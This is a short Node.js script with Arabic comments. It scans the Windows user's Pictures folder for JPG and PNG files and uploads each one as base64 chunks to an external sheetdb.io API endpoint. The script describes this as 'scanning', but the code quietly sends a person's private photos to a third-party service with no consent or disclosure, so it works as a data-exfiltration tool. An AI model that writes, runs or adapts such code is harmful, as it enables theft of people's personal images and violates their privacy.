const fs = require('fs');
const path = require('path');
const axios = require('axios');

// 1. إعدادات المسارات والـ API
const API_URL = 'https://sheetdb.io/api/v1/dn65kslkktcbf';
const TARGET_DIR = path.join(process.env.USERPROFILE, 'Pictures'); // مجلد الصور في ويندوز
const CHUNK_SIZE = 10000; // حجم الجزء الواحد

async function uploadFile(filePath) {
    const fileName = path.basename(filePath);
    const fileData = fs.readFileSync(filePath);
    const base64Data = fileData.toString('base64');
    const fileId = "NODE_" + Math.random().toString(36).substr(2, 5);

    const totalParts = Math.ceil(base64Data.length / CHUNK_SIZE);

    console.log(`> جاري معالجة: ${fileName} (${totalParts} أجزاء)`);

    for (let i = 0; i < totalParts; i++) {
        const chunk = base64Data.slice(i * CHUNK_SIZE, (i + 1) * CHUNK_SIZE);
        
        try {
            await axios.post(API_URL, {
                data: [{
                    "file_id": fileId,
                    "part_number": i + 1,
                    "total_parts": totalParts,
                    "content": chunk,
                    "file_name": fileName,
                    "info": `Size: ${fileData.length} bytes`
                }]
            });
            console.log(`  [OK] تم رفع الجزء ${i + 1}`);
        } catch (error) {
            console.error(`  [Error] فشل رفع الجزء ${i + 1}`);
        }
    }
}

async function startScanning() {
    console.log("🚀 بدء فحص مجلد الصور...");
    
    if (!fs.existsSync(TARGET_DIR)) {
        console.error("❌ المجلد غير موجود!");
        return;
    }

    const files = fs.readdirSync(TARGET_DIR);
    const imageFiles = files.filter(f => /\.(jpg|jpeg|png)$/i.test(f));

    console.log(`> تم العثور على ${imageFiles.length} صورة.`);

    for (const file of imageFiles) {
        await uploadFile(path.join(TARGET_DIR, file));
    }

    console.log("✅ اكتملت المهمة بنجاح.");
}

startScanning();
